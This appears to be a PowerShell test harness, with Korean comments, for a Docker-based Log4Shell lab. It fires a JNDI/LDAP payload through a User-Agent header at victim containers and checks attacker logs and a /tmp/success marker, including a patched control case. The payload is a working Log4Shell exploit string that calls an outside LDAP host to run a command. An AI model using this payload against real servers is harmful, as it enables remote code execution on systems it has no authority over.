# verify/run-check.ps1
# Log4Shell 랩 - 조건별 자동 검증 스크립트 (담당 C)
# 반드시 log4shell-lab 저장소 루트에서 실행할 것 (docker-compose.yml과 같은 위치)
#
# 사용법:
#   .\verify\run-check.ps1 -Condition 1      # 조건 1개만
#   .\verify\run-check.ps1 -All              # 조건 1~4 전부 순서대로
#   .\verify\run-check.ps1 -Condition 3 -LocalGadgetPayload '<팀원B가 공유한 로컬 가젯 페이로드>'
#
# 판정 기준은 docs/victim-handoff.md §9(검증/지표 규약)와 동일합니다:
#   1) JNDI/LDAP 질의 발생      -> attacker 로그의 "Received LDAP Query"
#   2) 원격/로컬 클래스 로딩 성공 -> attacker 로그의 "New HTTP Request" + "Response Code: 200"
#   3) 코드 실행 성공            -> victim 컨테이너 안 /tmp/success 파일 생성 여부
#   4) 패치 전후 차이            -> 조건④에서는 1)번(LDAP 질의) 자체가 없어야 정상

param(
    [ValidateSet(1,2,3,4)]
    [int]$Condition,
    [switch]$All,
    [string]$LocalGadgetPayload = ""   # 조건③ 전용. 비워두면 조건③은 건너뜀
)

$ErrorActionPreference = "Continue"
# PowerShell 7.3+ 에서는 외부 명령(docker 등)이 stderr로 찍는 평범한 진행 메시지까지
# 에러로 취급해서 스크립트가 멈추는 걸 방지
if (Get-Variable -Name PSNativeCommandUseErrorActionPreference -ErrorAction SilentlyContinue) {
    $PSNativeCommandUseErrorActionPreference = $false
}
$resultsDir = Join-Path $PSScriptRoot "results"
New-Item -ItemType Directory -Force -Path $resultsDir | Out-Null

# 표준 JNDI 페이로드: LDAP referral로 attacker에게 "touch /tmp/success" 실행을 요청
# (base64: touch /tmp/success) - 팀 전체가 공유하는 동일 성공 마커 규약
$standardPayload = '${jndi:ldap://attacker:1389/Basic/Command/Base64/dG91Y2ggL3RtcC9zdWNjZXNz}'

$targets = @{
    1 = @{ Victim = "victim-v1"; Payload = $standardPayload;      Desc = "원격 클래스 로딩 RCE" }
    2 = @{ Victim = "victim-v2"; Payload = $standardPayload;      Desc = "원격 로딩 차단 확인" }
    3 = @{ Victim = "victim-v2"; Payload = $LocalGadgetPayload;   Desc = "로컬 가젯 체인 RCE" }
    4 = @{ Victim = "victim-v3"; Payload = $standardPayload;      Desc = "패치 대조군 (질의 자체 차단 기대)" }
}

function Run-One {
    param([int]$num)

    $t = $targets[$num]
    if ([string]::IsNullOrWhiteSpace($t.Payload)) {
        Write-Host "조건 $num : 페이로드가 비어 있어 건너뜁니다 (-LocalGadgetPayload 지정 필요)" -ForegroundColor Yellow
        return
    }

    $stamp = Get-Date -Format "yyyyMMdd-HHmmss"
    $logFile = Join-Path $resultsDir "cond$num-$stamp.log"

    "=== 조건 $num : $($t.Desc) (대상: $($t.Victim)) ===" | Tee-Object -FilePath $logFile
    "실행 시각: $stamp" | Tee-Object -FilePath $logFile -Append
    "페이로드: $($t.Payload)" | Tee-Object -FilePath $logFile -Append

    # 이전 실행의 success 마커가 남아있지 않도록 정리
    docker compose exec $t.Victim sh -c "rm -f /tmp/success" 2>$null | Out-Null

    # 트리거 (User-Agent 헤더 방식 - docs/victim-handoff.md 권장)
    "`n--- 요청 응답 ---" | Tee-Object -FilePath $logFile -Append
    docker run --rm --network log4shell-lab_labnet curlimages/curl -s -g `
        -H "User-Agent: $($t.Payload)" "http://$($t.Victim):8080/" 2>&1 |
        Tee-Object -FilePath $logFile -Append

    Start-Sleep -Seconds 3

    # 지표: /tmp/success
    "`n--- /tmp/success 확인 ---" | Tee-Object -FilePath $logFile -Append
    docker compose exec $t.Victim sh -c "ls -l /tmp/success 2>&1" |
        Tee-Object -FilePath $logFile -Append

    # 지표: attacker 로그 (최근 20초)
    "`n--- attacker 로그 (최근 20초) ---" | Tee-Object -FilePath $logFile -Append
    docker logs --since 20s attacker 2>&1 | Tee-Object -FilePath $logFile -Append

    Write-Host "`n[조건 $num] 로그 저장됨: $logFile`n" -ForegroundColor Cyan
}

if ($All) {
    1..4 | ForEach-Object { Run-One $_ }
} elseif ($Condition) {
    Run-One $Condition
} else {
    Write-Host "사용법: .\verify\run-check.ps1 -Condition <1-4>  또는  -All" -ForegroundColor Yellow
}
